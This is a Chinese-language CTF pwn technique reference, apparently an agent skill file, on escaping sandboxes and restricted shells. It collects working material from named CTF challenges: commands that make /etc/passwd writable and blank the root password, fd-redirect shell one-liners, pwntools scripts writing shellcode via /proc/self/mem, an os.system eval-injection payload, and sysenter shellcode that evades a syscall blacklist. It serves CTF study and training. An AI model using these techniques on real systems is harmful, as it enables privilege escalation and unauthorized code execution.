# CTF Pwn - 沙箱逃逸与受限环境

## 目录
- [Python 沙箱逃逸](#python-sandbox-escape)
- [VM 利用（自定义字节码）](#vm-exploitation-custom-bytecode)
- [FUSE/CUSE 字符设备利用](#fusecuse-character-device-exploitation)
- [Busybox/受限 Shell 提权](#busyboxrestricted-shell-escalation)
- [Shell 技巧](#shell-tricks)
- [通过 /proc/self/mem 任意写入（BSidesSF 2025）](#write-anywhere-via-procselfmem-bsidessf-2025)
- [利用 process_vm_readv 失败实现沙箱逃逸（0CTF 2016）](#process_vm_readv-failure-as-sandbox-escape-0ctf-2016)
- [利用命名管道 mkfifo 绕过文件大小检查（Nuit du Hack 2016）](#named-pipe-mkfifo-for-file-size-check-bypass-nuit-du-hack-2016)
- [通过游戏逻辑触发 Lua 整数下溢（ASIS CTF Finals 2017）](#lua-integer-underflow-via-game-logic-asis-ctf-finals-2017)
- [CPU 模拟器 Print 操作码 Python eval 注入（Midnight Sun CTF 2018）](#cpu-emulator-print-opcode-python-eval-injection-midnight-sun-ctf-2018)
- [通过 sysenter 与不常见系统调用绕过 Unicorn 模拟器系统调用黑名单（Meepwn CTF Quals 2018）](#unicorn-emulator-syscall-blacklist-bypass-via-sysenter-and-uncommon-syscalls-meepwn-ctf-quals-2018)
- [自定义 VM swap 指针自覆写（HITCON 2018）](#custom-vm-swap-pointer-self-overwrite-hitcon-2018)

---

## Python 沙箱逃逸

Python jail/沙箱逃逸技术（AST 绕过、audit hook 绕过、基于 MRO 的 builtin 恢复、装饰器链、受限字符集技巧等）已在 `ctf-misc` 技能中全面涵盖——如需 pyjail 技术请调用 `/ctf-misc`。

## VM 利用（自定义字节码）

**模式（TerViMator，Pragyan 2026）：** 带寄存器、操作码、系统调用的自定义 VM。Full RELRO + NX + PIE。

**VM 系统调用中的常见漏洞：**
- **越界读/写：** 未做边界检查的 `inspect(obj, offset)` 和 `write_byte(obj, offset, val)` 允许读取/修改超出已分配缓冲区的对象结构体数据
- **通过 name 溢出结构体：** `name(obj, length)` 直接写入对象结构体，允许溢出到相邻结构体字段

**利用模式：**
1. 分配两个对象（data + exec）
2. 使用越界 `inspect` 读取 exec 对象的 XOR 编码函数指针以泄露 PIE 基址
3. 使用 `name` 溢出，用 `win() ^ KEY` 重写 exec 对象的指针
4. `execute(obj)` 解码并调用被修补后的函数指针

## FUSE/CUSE 字符设备利用

**FUSE**（用户空间文件系统）/ **CUSE**（用户空间字符设备）

**关键洞察：** FUSE/CUSE 设备以设备守护进程的权限在用户空间运行处理代码。如果守护进程以 root 运行并通过 write 处理程序暴露命令接口，任何能写入该设备文件的用户都能获得 root 级操作（chmod、文件读写）。

**识别：**
- 寻找 `cuse_lowlevel_main()` 或 `fuse_main()` 调用
- 带 `open`、`read`、`write` 处理程序的设备操作结构体
- 通过 `DEVNAME=backdoor` 或类似方式注册的设备名

**常见漏洞模式：**
```c
// Backdoor pattern: write handler with command parsing
void backdoor_write(const char *input, size_t len) {
    char *cmd = strtok(input, ":");
    char *file = strtok(NULL, ":");
    char *mode = strtok(NULL, ":");
    if (!strcmp(cmd, "b4ckd00r")) {
        chmod(file, atoi(mode));  // Arbitrary chmod!
    }
}
```

**利用：**
```bash
# Change /etc/passwd permissions via custom device
echo "b4ckd00r:/etc/passwd:511" > /dev/backdoor

# 511 decimal = 0777 octal (rwx for all)
# Now modify passwd to get root
echo "root::0:0:root:/root:/bin/sh" > /etc/passwd
su root
```

**通过修改 passwd 提权：**
1. 通过后门使 `/etc/passwd` 可写
2. 将 root 行替换为 `root::0:0:root:/root:/bin/sh`（无密码）
3. 无密码提示地执行 `su root`

## Busybox/受限 Shell 提权

当处于没有 sudo 的受限环境时：
1. 通过字符设备寻找可写路径
2. 以系统文件为目标：`/etc/passwd`、`/etc/shadow`、`/etc/sudoers`
3. 修改权限再修改内容以获取 root

**关键洞察：** 在没有 sudo 的受限环境中，寻找自定义字符设备（`/dev/backdoor`）或可写的系统文件。任何对 `/etc/passwd`（移除 root 的密码哈希）或 `/etc/sudoers`（添加 NOPASSWD 条目）的写原语都能获得 root。

## Shell 技巧

**文件描述符重定向（无需反向 shell）：**
```bash
# Redirect stdin/stdout to client socket (fd 3 common for network)
exec <&3; sh >&3 2>&3

# Or as single command string
exec<&3;sh>&3
```
- 网络服务器通常将客户端连接放在 fd 3
- 避免出站连接的防火墙问题
- 在拥有命令执行但字符受限时有效

**查找正确的 fd：**
```bash
ls -la /proc/self/fd           # List open file descriptors
```

**简短的 shellcode 替代方案：**
- `sh<&3 >&3` - 最小化的 shell 重定向
- 在某些 shell 中使用 `$0` 代替 `sh`

**关键洞察：** 网络服务器通常将客户端 socket 放在 fd 3。将 stdin/stdout 重定向到该 fd（`exec <&3; sh >&3 2>&3`）即可通过现有连接获得交互式 shell，而无需反向 shell 所需的出站连接。

---

## 通过 /proc/self/mem 任意写入（BSidesSF 2025）

当服务允许以任意偏移写入任意文件时，以 `/proc/self/mem` 为目标进行代码注入：

```python
from pwn import *

# Service API: send filename, offset, content
def write_mem(r, offset, data):
    r.sendline(b'/proc/self/mem')
    r.sendline(str(offset).encode())
    r.sendline(data)

# 1. Leak a return address from the stack (or use known binary address)
# 2. Write shellcode to a writable+executable region (or reuse existing code)
# 3. Overwrite return address to point to shellcode

shellcode = asm(shellcraft.sh())

r = remote(host, port)
# Overwrite code at known address (e.g., after close@plt returns)
write_mem(r, target_code_addr, shellcode)
```

**关键洞察：** `/proc/self/mem` 提供对进程虚拟内存的随机访问读写，绕过 mmap 强制执行的页保护。即使代码段通过常规 mmap 映射为只读，写入 text 段（代码）仍然可行——内核直接通过页表完成写入。这使其等价于调试器的 `PTRACE_POKETEXT`。

**要求：** 文件写原语必须能处理二进制数据（空字节）。目标偏移必须是有效的已映射虚拟地址。

---

### 利用 process_vm_readv 失败实现沙箱逃逸（0CTF 2016）

**模式：** 沙箱通过调用 `process_vm_readv()` 再调用 `realpath()` 来验证文件路径。通过仅以 `PROT_READ` 映射内存（沙箱进程无法通过 `process_vm_readv` 远程读取），路径验证会静默失败，从而绕过检查。

```c
// Create memory at fixed address with only read permission
mmap(0x13370000, 0x1000, PROT_READ, MAP_FIXED|MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
// Store path string there -- sandbox's process_vm_readv fails
// realpath() also fails -- path check bypassed entirely
// Then: open("/flag") succeeds through the sandbox
```

**关键洞察：** 使用 `process_vm_readv` 的沙箱路径验证假定验证要么成功，要么拒绝。失败情况（内存不可读）未被处理，从而造成绕过。被沙箱化的进程可以正常读取自己的内存，但监督进程无法通过 `process_vm_readv` 读取它。

**参考：** 0CTF 2016

---

### 利用命名管道 mkfifo 绕过文件大小检查（Nuit du Hack 2016）

**模式：** 二进制读取文件并在处理前检查其大小。命名管道（FIFO）报告 `st_size = 0`（经由 `stat()`），但读取时会交付任意数据，从而绕过基于大小的溢出防护。

```bash
mkfifo /tmp/payload_pipe
# In background, feed overflow payload to the pipe
cat exploit_data > /tmp/payload_pipe &
# Binary sees size=0, skips bounds check, reads arbitrary data
./vulnerable_binary /tmp/payload_pipe
```

结合符号链接以复用字符串：`ln -s /flag arena.c` 利用二进制中已有的字符串作为 ROP 链的目标文件名。

**关键洞察：** 命名管道始终报告 `st_size = 0`（在 `stat()` 中），绕过任何基于大小的缓冲区分配或边界检查，同时通过 `read()` 交付任意长度的数据。任何使用 `stat()` 在 `read()` 之前预分配或验证的二进制都易受攻击。

**参考：** Nuit du Hack 2016

---

### 通过游戏逻辑触发 Lua 整数下溢（ASIS CTF Finals 2017）

**模式：** 基于文本的游戏（用 Lua 编写），带库存管理。两个独立的百分比削减按顺序作用于同一个值，且不对合并结果设上限：先应用 100% 衰减将库存清零，然后对已为零的值应用 10% 惩罚，导致整数下溢到零以下。出售下溢后的物品可产生无限金钱（游戏将巨大的负数量视为巨大的正销售值，或回绕为无符号最大值）。

**有漏洞的逻辑：**
```lua
-- Applied sequentially, no combined-total check:
inventory = inventory - math.floor(inventory * 0.10)  -- 10% penalty first
inventory = inventory - math.floor(inventory * 1.00)  -- 100% decay = zeroed

-- If applied in the other order, or combined:
-- 100% decay → inventory = 0
-- 10% of 0 = 0 → total reduction = 100%, no underflow

-- But with uncapped sequential application:
-- Step 1: inventory -= inventory * decay_rate  (e.g., decay=100% → 0)
-- Step 2: inventory -= extra_penalty           (penalty on already-zero → negative)
-- Result: inventory = -penalty_amount  (wraps or treated as large positive)
```

**利用：**
```python
# 1. Identify the two independent reduction events in the game loop
#    (e.g., end-of-round decay AND a transaction penalty)
# 2. Trigger both in the same game tick without intermediate capping
# 3. Verify inventory went negative (may display as large number or 0 + debt)
# 4. Sell the underflowed items: game calculates price * negative_count
#    → negative total, or wraps to huge positive → unlimited currency
# 5. Use unlimited currency to purchase the flag item
```

**关键洞察：** 游戏经济中的业务逻辑缺陷可以在没有任何内存破坏的情况下造成整数下溢——两个超过 100% 且不设上限的百分比削减会使目标变量下溢。寻找任何在同一 tick 中对同一整数值应用多个独立百分比修改的游戏机制。

**参考：** ASIS CTF Finals 2017

---

### CPU 模拟器 Print 操作码 Python eval 注入（Midnight Sun CTF 2018）

**模式：** 自定义 CPU 模拟器的 print 函数使用 `eval('"' + string_buffer + '"')` 处理输出中的转义序列。使用 ADD 操作码在模拟器内存中逐字符构建字符串，然后注入：`"+__import__("os").system("cmd")#` 以逃逸字符串字面量并执行任意 Python。

**利用策略：**
1. 模拟器实现了一套自定义指令集，包括 ADD、MOV、PRINT 等。
2. PRINT 操作码从模拟器内存读取字符串并传给 `eval('"' + s + '"')`，以处理 `\n`、`\t` 等转义序列
3. 使用 ADD 操作码在模拟器内存中逐字符构建注入字符串
4. 注入的字符串 `"+__import__("os").system("cmd")#` 关闭开头的引号，与 `__import__("os").system()` 拼接，并由 `#` 注释掉末尾的引号

```python
from pwn import *

# Emulator opcodes (example encoding)
ADD = 0x01   # ADD addr, immediate_byte
PRINT = 0x58  # Print string from memory (triggers eval)

def build_char(c):
    """Generate ADD opcodes to set a memory byte to character c"""
    addr = current_mem_ptr()
    return bytes([ADD, addr, ord(c)])

# Build injection payload in emulator memory
cmd = "cat /flag"
injection = '''"+__import__("os").system("%s")#''' % cmd

program = b""
for c in injection:
    program += build_char(c)

# Trigger PRINT opcode -> eval('"' + injection + '"')
# eval becomes: eval('""+__import__("os").system("cat /flag")#"')
# The # comments out the trailing quote
program += bytes([PRINT, 0x00])  # PRINT from address 0

io = remote('target', 1337)
io.send(program)
io.interactive()
```

**关键洞察：** 当模拟器或解释器使用 `eval()` 处理字符串输出（例如用于处理转义序列）时，注入一个引号来关闭字符串字面量，然后链接任意 Python 代码。`#` 注释字符会截断任何尾随语法。这是经典的 eval 注入——模拟器信任自己的内存内容，但攻击者可以通过正常 CPU 操作码控制内存。

**参考：** Midnight Sun CTF 2018

---

### 通过 sysenter 与不常见系统调用绕过 Unicorn 模拟器系统调用黑名单（Meepwn CTF Quals 2018）

**模式：** 基于 Unicorn 的 shellcode 运行器钩住 `UC_HOOK_INSN` 以处理 `int 0x80`，并使用 `UC_HOOK_MEM_*`，以阻止被禁止的系统调用号（execve、read、write、mmap）。过滤器仅覆盖 `int 0x80` 入口以及作者想到的少数系统调用。

**绕过：**
1. 使用 `sysenter` 代替 `int 0x80`——Unicorn 的 `INT` 钩子在快速入口路径上不会触发。
2. 使用不在黑名单上的功能等价系统调用：
   - `dup3` 代替 `dup2`
   - `openat` 代替 `open`
   - `pread64` 代替 `read`
   - `sendfile` 将文件描述符内容直接移到另一个 fd，而不触碰 `write`
3. 对 payload 分阶段处理，使最终阶段执行 `execve("/bin/sh", ...)`——通过 `sys_socketcall`（操作码 `0x66`）+ 精心构造的系统调用模式转换——如果连 `execve` 也在黑名单中。

```asm
; Swap file from /flag to stdout without read/write
mov eax, 0x123            ; __NR_openat
mov ebx, -100             ; AT_FDCWD
lea ecx, [flag_path]
xor edx, edx
sysenter                  ; NOT int 0x80 — bypasses Unicorn INT hook

; fd is now in eax
mov ebx, eax              ; src fd
mov ecx, 1                ; dst fd (stdout)
xor edx, edx              ; NULL offset
mov esi, 0x1000           ; count
mov eax, 0xbb             ; __NR_sendfile
sysenter
```

**关键洞察：** Unicorn 中的指令级过滤器钩住特定的操作码。如果过滤器只监视 `int 0x80`，那么任何其他系统调用入口（`sysenter`、`syscall`，以及 x86-32 测试构建上的 `int 0x2e`）都会溜过去。始终枚举功能等价的系统调用：`dup3/openat/pread64/sendfile/writev/mmap2` 几乎覆盖了 `execve/read/write/mmap` 黑名单遗漏的一切。

**参考：** Meepwn CTF Quals 2018 — writeups 10415, 10428

---

## 自定义 VM swap 指针自覆写（HITCON 2018）

**模式：** 自定义 VM 暴露了 `swap(a, b)` 指令，它读取相对于已保存 `sp` 的两个栈索引。如果 VM 从不校验 `sp_nxt` 是否在边界内，调用 `swap(-1, 0)` 或 `swap(-2, -1)` 会寻址到内部的 `sp_nxt` 本身，并将其与某个栈槽交换。随后的指令便可在任意内存上操作。

```text
swap(-1, 0)     # treats &sp_nxt as stack[-1]; swaps sp_nxt <-> stack[0]
# sp_nxt now points wherever stack[0] used to; writes go anywhere
```

链接一个 `push`，将 shellcode 字节存储到新指针处，然后重定向 VM 分发表中的函数指针到 shellcode 区域。

**关键洞察：** 任何能够改写自身状态指针的 VM 原语都是一种直接的任意写原语。始终探测 VM 操作码的边界条件，看栈指针本身是否可被寻址。

**参考：** HITCON CTF 2018 — Abyss I, writeups 11918-11919
